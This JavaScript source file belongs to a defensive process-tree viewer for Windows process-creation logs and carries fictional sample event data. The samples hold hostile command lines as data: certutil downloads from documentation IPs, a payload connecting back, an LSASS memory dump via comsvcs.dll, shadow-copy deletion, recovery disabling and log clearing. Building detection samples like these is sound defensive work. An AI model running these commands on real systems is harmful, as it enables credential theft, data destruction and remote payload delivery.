import { analyze, branchIds, toCsv, treeText, walk } from "../lib/proctree.js";
import { $, attackTag, copyButton, download, empty, findingsList, h, live, pill, sendToMenu, ticketButton } from "../ui.js";

// ---------- fictional samples ----------

// Harmless stand-in for an encoded payload: PowerShell -EncodedCommand is Base64 of UTF-16LE text.
function encodePs(text) {
  let bin = "";
  for (const ch of text) {
    const c = ch.charCodeAt(0);
    bin += String.fromCharCode(c & 0xff, c >> 8);
  }
  return btoa(bin);
}

const esc = (s) => String(s).replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;").replace(/"/g, "&quot;");

function sysmonXml(p) {
  const d = (name, v) => `<Data Name="${name}">${esc(v)}</Data>`;
  return [
    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">',
    `<System><Provider Name="Microsoft-Windows-Sysmon"/><EventID>1</EventID><TimeCreated SystemTime="${p.time.replace(" ", "T")}0000Z"/><Computer>WS-FIN-07.northwind-trading.example</Computer></System>`,
    "<EventData>",
    d("RuleName", "-"),
    d("UtcTime", p.time),
    d("ProcessGuid", `{7c1e4a2b-0d55-6762-${p.g}-000000001f00}`),
    d("ProcessId", p.pid),
    d("Image", p.image),
    d("CommandLine", p.cmd),
    d("CurrentDirectory", p.dir ?? "C:\\Users\\mara.lindqvist\\Documents\\"),
    d("User", p.user ?? "NORTHWIND\\mara.lindqvist"),
    d("IntegrityLevel", p.il ?? "Medium"),
    d("ParentProcessGuid", `{7c1e4a2b-0d55-6762-${p.pg}-000000001f00}`),
    d("ParentProcessId", p.ppid),
    d("ParentImage", p.pimage),
    d("ParentCommandLine", p.pcmd),
    "</EventData>",
    "</Event>",
  ].join("\n");
}

function macroSample() {
  const enc = encodePs("Write-Output 'sockit sample'");
  const word = '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" /n "C:\\Users\\mara.lindqvist\\Downloads\\Invoice_44817.docm" /o ""';
  const cmd = `cmd.exe /c powershell -nop -w hidden -enc ${enc}`;
  const ps = `powershell  -nop -w hidden -enc ${enc}`;
  const certutil = "certutil.exe -urlcache -split -f http://198.51.100.77/cdn/u.bin C:\\Users\\Public\\u.dll";
  const rundll = "rundll32.exe C:\\Users\\Public\\u.dll,Start";
  const events = [
    { time: "2026-12-20 09:41:02.118", g: "a001", pid: 6120, image: "C:\\Windows\\explorer.exe", cmd: "C:\\Windows\\Explorer.EXE", pg: "a000", ppid: 6044, pimage: "C:\\Windows\\System32\\userinit.exe", pcmd: "C:\\Windows\\system32\\userinit.exe" },
    { time: "2026-12-20 09:52:10.402", g: "a002", pid: 7344, image: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", cmd: word, pg: "a001", ppid: 6120, pimage: "C:\\Windows\\explorer.exe", pcmd: "C:\\Windows\\Explorer.EXE" },
    { time: "2026-12-20 09:52:31.877", g: "a003", pid: 2216, image: "C:\\Windows\\System32\\cmd.exe", cmd, pg: "a002", ppid: 7344, pimage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", pcmd: word },
    { time: "2026-12-20 09:52:31.990", g: "a004", pid: 1408, image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", cmd: ps, pg: "a003", ppid: 2216, pimage: "C:\\Windows\\System32\\cmd.exe", pcmd: cmd },
    { time: "2026-12-20 09:52:35.214", g: "a005", pid: 5560, image: "C:\\Windows\\System32\\certutil.exe", cmd: certutil, pg: "a004", ppid: 1408, pimage: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", pcmd: ps },
    { time: "2026-12-20 09:52:41.660", g: "a006", pid: 3032, image: "C:\\Windows\\System32\\rundll32.exe", cmd: rundll, pg: "a004", ppid: 1408, pimage: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", pcmd: ps },
    { time: "2026-12-20 09:52:44.021", g: "a007", pid: 4476, image: "C:\\Windows\\System32\\schtasks.exe", cmd: 'schtasks.exe /create /sc onlogon /tn "OneSync Refresh" /tr "rundll32.exe C:\\Users\\Public\\u.dll,Start" /f', pg: "a004", ppid: 1408, pimage: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", pcmd: ps },
    { time: "2026-12-20 09:53:02.310", g: "a008", pid: 6688, image: "C:\\Users\\mara.lindqvist\\AppData\\Roaming\\svch0st.exe", cmd: "C:\\Users\\mara.lindqvist\\AppData\\Roaming\\svch0st.exe -k netsvc", pg: "a006", ppid: 3032, pimage: "C:\\Windows\\System32\\rundll32.exe", pcmd: rundll },
    { time: "2026-12-20 09:55:12.004", g: "a009", pid: 7712, image: "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", cmd: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE" "C:\\Users\\mara.lindqvist\\Documents\\Q4-budget.xlsx"', pg: "a001", ppid: 6120, pimage: "C:\\Windows\\explorer.exe", pcmd: "C:\\Windows\\Explorer.EXE" },
  ];
  return `<Events>\n${events.map(sysmonXml).join("\n")}\n</Events>`;
}

function sec4688(p) {
  const d = (name, v) => `    <Data Name="${name}">${esc(v)}</Data>`;
  return [
    '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">',
    `  <System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4688</EventID><TimeCreated SystemTime="${p.time}"/><Computer>WEB-02.northwind-trading.example</Computer></System>`,
    "  <EventData>",
    d("SubjectUserSid", p.sid ?? "S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415"),
    d("SubjectUserName", p.user ?? "DefaultAppPool"),
    d("SubjectDomainName", p.domain ?? "IIS APPPOOL"),
    d("SubjectLogonId", "0x3e4f1"),
    d("NewProcessId", p.pid),
    d("NewProcessName", p.image),
    d("TokenElevationType", "%%1936"),
    d("ProcessId", p.ppid),
    d("CommandLine", p.cmd),
    d("TargetUserSid", "S-1-0-0"),
    d("TargetUserName", "-"),
    d("TargetDomainName", "-"),
    d("TargetLogonId", "0x0"),
    d("ParentProcessName", p.pimage),
    d("MandatoryLabel", "S-1-16-12288"),
    "  </EventData>",
    "</Event>",
  ].join("\n");
}

function webshellSample() {
  const W3WP = "C:\\Windows\\System32\\inetsrv\\w3wp.exe";
  const CMD = "C:\\Windows\\System32\\cmd.exe";
  const t = (m, s) => `2026-12-20T14:${String(m).padStart(2, "0")}:${String(s).padStart(2, "0")}.${String(100 + m * 7 + s).padStart(7, "0")}Z`;
  const shell = (time, pid, args) => ({ time, pid, image: CMD, ppid: "0xe10", pimage: W3WP, cmd: `cmd /c ${args}` });
  const events = [
    { time: t(2, 5), pid: "0xe10", image: W3WP, ppid: "0x3c4", pimage: "C:\\Windows\\System32\\svchost.exe", cmd: 'c:\\windows\\system32\\inetsrv\\w3wp.exe -ap "DefaultAppPool" -v "v4.0" -l "webengine4.dll" -a \\\\.\\pipe\\iisipm5f0d -h "C:\\inetpub\\temp\\apppools\\DefaultAppPool\\DefaultAppPool.config" -w "" -m 0', user: "WEB-02$", domain: "NORTHWIND", sid: "S-1-5-18" },
    shell(t(31, 12), "0x1a2c", "whoami"),
    { time: t(31, 12), pid: "0x1b40", image: "C:\\Windows\\System32\\whoami.exe", ppid: "0x1a2c", pimage: CMD, cmd: "whoami" },
    shell(t(31, 40), "0x1c18", "ipconfig /all"),
    { time: t(31, 40), pid: "0x1c24", image: "C:\\Windows\\System32\\ipconfig.exe", ppid: "0x1c18", pimage: CMD, cmd: "ipconfig  /all" },
    shell(t(32, 15), "0x1d04", "net user /domain"),
    { time: t(32, 15), pid: "0x1d10", image: "C:\\Windows\\System32\\net.exe", ppid: "0x1d04", pimage: CMD, cmd: "net  user /domain" },
    { time: t(32, 15), pid: "0x1d1c", image: "C:\\Windows\\System32\\net1.exe", ppid: "0x1d10", pimage: "C:\\Windows\\System32\\net.exe", cmd: "C:\\Windows\\system32\\net1  user /domain" },
    // PID 0x1a2c is reused here: the new cmd.exe must not be confused with the first one.
    shell(t(33, 2), "0x1a2c", "systeminfo"),
    { time: t(33, 3), pid: "0x1e08", image: "C:\\Windows\\System32\\systeminfo.exe", ppid: "0x1a2c", pimage: CMD, cmd: "systeminfo" },
    shell(t(35, 48), "0x1f30", "certutil -urlcache -f http://203.0.113.45/s/p.exe C:\\Windows\\Temp\\p.exe"),
    { time: t(35, 48), pid: "0x1f3c", image: "C:\\Windows\\System32\\certutil.exe", ppid: "0x1f30", pimage: CMD, cmd: "certutil  -urlcache -f http://203.0.113.45/s/p.exe C:\\Windows\\Temp\\p.exe" },
    shell(t(36, 20), "0x2008", "C:\\Windows\\Temp\\p.exe -connect 203.0.113.45:8443"),
    { time: t(36, 20), pid: "0x2014", image: "C:\\Windows\\Temp\\p.exe", ppid: "0x2008", pimage: CMD, cmd: "C:\\Windows\\Temp\\p.exe  -connect 203.0.113.45:8443" },
  ];
  return `<Events>\n${events.map(sec4688).join("\n")}\n</Events>`;
}

function hokSample() {
  const WS = "ws-hr-12.northwind-trading.example";
  const FS = "srv-fs-01.northwind-trading.example";
  const CMD = "C:\\Windows\\System32\\cmd.exe";
  let n = 0;
  const ev = (host, m, s, pid, path, cmd, ppid, ppath, pcmd, account = ["northwind", "d.varga"]) => {
    n++;
    const i = path.lastIndexOf("\\");
    const pi = ppath.lastIndexOf("\\");
    return JSON.stringify({
      Timestamp: `2026-12-21T08:${String(m).padStart(2, "0")}:${String(s).padStart(2, "0")}.${String(n * 37).padStart(3, "0")}Z`,
      DeviceName: host,
      ActionType: "ProcessCreated",
      FileName: path.slice(i + 1),
      FolderPath: path,
      ProcessId: pid,
      ProcessCommandLine: cmd,
      AccountDomain: account[0],
      AccountName: account[1],
      InitiatingProcessFileName: ppath.slice(pi + 1),
      InitiatingProcessFolderPath: ppath,
      InitiatingProcessId: ppid,
      InitiatingProcessCommandLine: pcmd,
    });
  };
  const sys = ["nt authority", "system"];
  const SHELL = '"cmd.exe"';
  return [
    ev(WS, 10, 4, 9120, CMD, SHELL, 5012, "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE"),
    ev(WS, 10, 21, 9244, "C:\\Windows\\System32\\whoami.exe", "whoami  /all", 9120, CMD, SHELL),
    ev(WS, 10, 48, 9300, "C:\\Windows\\System32\\net.exe", 'net  group "Domain Admins" /domain', 9120, CMD, SHELL),
    ev(WS, 11, 30, 9388, "C:\\Windows\\System32\\nltest.exe", "nltest  /dclist:northwind-trading.example", 9120, CMD, SHELL),
    ev(WS, 12, 2, 9410, "C:\\Windows\\System32\\nltest.exe", "nltest  /domain_trusts", 9120, CMD, SHELL),
    ev(WS, 12, 40, 9472, "C:\\Windows\\System32\\quser.exe", "quser", 9120, CMD, SHELL),
    ev(WS, 13, 5, 9510, "C:\\Windows\\System32\\tasklist.exe", "tasklist  /v", 9120, CMD, SHELL),
    ev(WS, 13, 33, 9566, "C:\\Windows\\System32\\systeminfo.exe", "systeminfo", 9120, CMD, SHELL),
    ev(WS, 16, 10, 9640, "C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\debug.bin full", 9120, CMD, SHELL),
    ev(WS, 19, 55, 9702, "C:\\Windows\\System32\\wbem\\WMIC.exe", 'wmic  /node:10.20.1.15 process call create "cmd.exe /q /c vssadmin delete shadows /all /quiet"', 9120, CMD, SHELL),
    ev(FS, 19, 57, 3388, CMD, "cmd.exe /q /c vssadmin delete shadows /all /quiet", 2204, "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe", "C:\\Windows\\system32\\wbem\\wmiprvse.exe -secured -Embedding", ["northwind", "d.varga"]),
    ev(FS, 19, 57, 3412, "C:\\Windows\\System32\\vssadmin.exe", "vssadmin  delete shadows /all /quiet", 3388, CMD, "cmd.exe /q /c vssadmin delete shadows /all /quiet"),
    ev(FS, 21, 3, 3530, CMD, "cmd.exe /c bcdedit /set {default} recoveryenabled No & wevtutil cl Security", 668, "C:\\Windows\\System32\\services.exe", "C:\\Windows\\system32\\services.exe", sys),
    ev(FS, 21, 9, 3604, "C:\\ProgramData\\svchost.exe", "C:\\ProgramData\\svchost.exe -k LocalService", 3530, CMD, "cmd.exe /c bcdedit /set {default} recoveryenabled No & wevtutil cl Security", sys),
    ev(FS, 22, 0, 3720, "C:\\Windows\\System32\\notepad.exe", "notepad.exe C:\\Shares\\HR\\readme.txt", 4410, "C:\\Windows\\explorer.exe", "C:\\Windows\\Explorer.EXE", ["northwind", "svc.backup"]),
  ].join("\n");
}

const SAMPLES = { macro: macroSample, webshell: webshellSample, hok: hokSample };

// ---------- rendering ----------

const MAX_NODES = 400;
const SHORT_CMD = 140;
let current = null;

function summaryText(r) {
  const fmt = Object.entries(r.formats).map(([k, v]) => `${v} ${k}`).join(", ");
  const parts = [`${r.events.length} process event${r.events.length === 1 ? "" : "s"}${fmt ? ` (${fmt})` : ""}`, `${r.roots.length} tree${r.roots.length === 1 ? "" : "s"}`, `${r.flagged.length} flagged process${r.flagged.length === 1 ? "" : "es"}`];
  if (r.skipped) parts.push(`${r.skipped} other event${r.skipped === 1 ? "" : "s"} skipped`);
  if (r.truncated) parts.push("input capped at 50,000 events");
  return parts.join(" · ");
}

function nodeRow(n, multiHost) {
  const time = n.time ? h("span.pt-meta", {}, n.time) : null;
  const flags = n.flags.length
    ? h(
        "span.pt-flags",
        {},
        n.flags.map((f) => h("span.pt-flag", { title: f.why }, pill(f.severity, f.title), " ", attackTag(f.attack))),
      )
    : null;
  return h(
    "div.pt-row",
    {},
    h("code.pt-name", {}, n.name),
    h("span.pt-meta", {}, `PID ${n.pid ?? "?"}`),
    n.ghost ? h("span.pt-meta.pt-ghost-note", {}, "not in data") : null,
    n.user ? h("span.pt-meta", {}, n.user) : null,
    time,
    multiHost && n.host ? h("span.pt-meta", {}, n.host) : null,
    flags,
  );
}

function cmdBlock(n) {
  if (!n.cmd) return null;
  const short = n.cmd.length > SHORT_CMD ? `${n.cmd.slice(0, SHORT_CMD)}…` : n.cmd;
  return h(
    "details.pt-cmd",
    {},
    h("summary", {}, h("code", {}, short)),
    h("pre.mono", {}, n.cmd),
    n.decoded ? [h("p.hint", {}, "Decoded -EncodedCommand:"), h("pre.mono", {}, n.decoded)] : null,
    n.image && n.image !== n.name ? h("p.hint", {}, "Image: ", h("code", {}, n.image)) : null,
    n.flags.length ? h("ul.pt-why", {}, n.flags.map((f) => h("li", {}, h("strong", {}, `${f.title}: `), f.why))) : null,
    h("div.toolbar", {}, copyButton(n.cmd, "Copy command line"), sendToMenu(n.cmd, "command")),
  );
}

function renderTree() {
  const r = current;
  const box = $("#tree");
  if (!r) return;
  const onlyFlagged = $("#only-flagged").checked;
  const q = $("#filter").value.trim().toLowerCase();
  let keep = null;
  if (onlyFlagged || q) {
    keep = branchIds(r, (n) => (!onlyFlagged || n.flags.length > 0) && (!q || `${n.name} ${n.pid ?? ""} ${n.user} ${n.cmd} ${n.image}`.toLowerCase().includes(q)));
  }
  const multiHost = new Set(r.nodes.map((x) => x.host.toLowerCase())).size > 1;
  const top = h("ul.ptree");
  const stack = [top];
  let shown = 0;
  let total = 0;
  walk(
    r.roots,
    (n, depth) => {
      total++;
      if (shown >= MAX_NODES) return;
      shown++;
      stack.length = depth + 1;
      const li = h(`li${n.flags.length ? `.pt-flagged.pt-${n.severity}` : ""}${n.ghost ? ".pt-ghost" : ""}`, {}, nodeRow(n, multiHost), cmdBlock(n));
      stack[depth].append(li);
      if (n.children.length) {
        const ul = h("ul");
        li.append(ul);
        stack[depth + 1] = ul;
      }
    },
    keep,
  );
  // Drop empty child lists left by the filter.
  for (const ul of top.querySelectorAll("ul")) if (!ul.children.length) ul.remove();
  $("#tree-title").textContent = keep ? `Process tree (${total} of ${r.nodes.length + r.ghosts.length} shown)` : `Process tree (${r.nodes.length} processes)`;
  box.replaceChildren(
    total ? top : empty(onlyFlagged && !r.flagged.length ? "Nothing was flagged." : "No process matches the filter."),
    total > shown ? h("p.hint", {}, `Showing the first ${shown} of ${total} processes. Use the filter, or copy / download the full tree.`) : null,
  );
}

function ticket(r) {
  return {
    summary: `Process tree: ${summaryText(r)}`,
    findings: r.findings,
    notes: treeText(r, { keep: r.flagged.length ? branchIds(r, (n) => n.flags.length > 0) : null, cmdWidth: 200 }),
  };
}

function render() {
  const raw = $("#input").value;
  if (!raw.trim()) {
    current = null;
    $("#tree-panel").hidden = true;
    $("#results").replaceChildren(empty("Paste process-creation events above, open a file, or load a sample."));
    return;
  }
  const r = analyze(raw);
  current = r;
  if (!r.events.length) {
    $("#tree-panel").hidden = true;
    $("#results").replaceChildren(
      empty(
        r.skipped
          ? `Found ${r.skipped} event${r.skipped === 1 ? "" : "s"}, but none were process creations (Sysmon 1 / Security 4688) with a PID and image.`
          : "No process-creation events recognised. Paste Sysmon 1 / Security 4688 XML or text, JSON / NDJSON, or CSV with a header row.",
      ),
    );
    return;
  }
  const flaggedOnly = () => treeText(r, { keep: branchIds(r, (n) => n.flags.length > 0) });
  $("#results").replaceChildren(
    h(
      "div.toolbar.top",
      {},
      h("p.hint", {}, summaryText(r)),
      h("span.spacer"),
      copyButton(() => treeText(r), "Copy tree as text"),
      r.flagged.length ? copyButton(flaggedOnly, "Copy flagged branches") : null,
      h("button.small.ghost", { type: "button", onclick: () => download("process-tree.csv", toCsv(r), "text/csv") }, "Download CSV"),
      ticketButton(() => ticket(r)),
    ),
    h("div.panel", {}, h("h2", {}, "Findings"), r.findings.length ? findingsList(r.findings) : empty("No suspicious lineage or command lines found.")),
  );
  $("#tree-panel").hidden = false;
  renderTree();
}

async function readFile(file) {
  const buf = new Uint8Array(await file.arrayBuffer());
  const enc = buf[0] === 0xff && buf[1] === 0xfe ? "utf-16le" : buf[0] === 0xfe && buf[1] === 0xff ? "utf-16be" : "utf-8";
  return new TextDecoder(enc).decode(buf);
}

document.querySelectorAll("[data-sample]").forEach((b) =>
  b.addEventListener("click", () => {
    $("#input").value = SAMPLES[b.dataset.sample]();
    render();
  }),
);
$("#clear").addEventListener("click", () => {
  $("#input").value = "";
  $("#filter").value = "";
  render();
});
$("#file").addEventListener("change", async (e) => {
  const file = e.target.files?.[0];
  if (!file) return;
  $("#input").value = await readFile(file);
  render();
});
live([$("#only-flagged"), $("#filter")], renderTree);
live([$("#input")], render, 250);
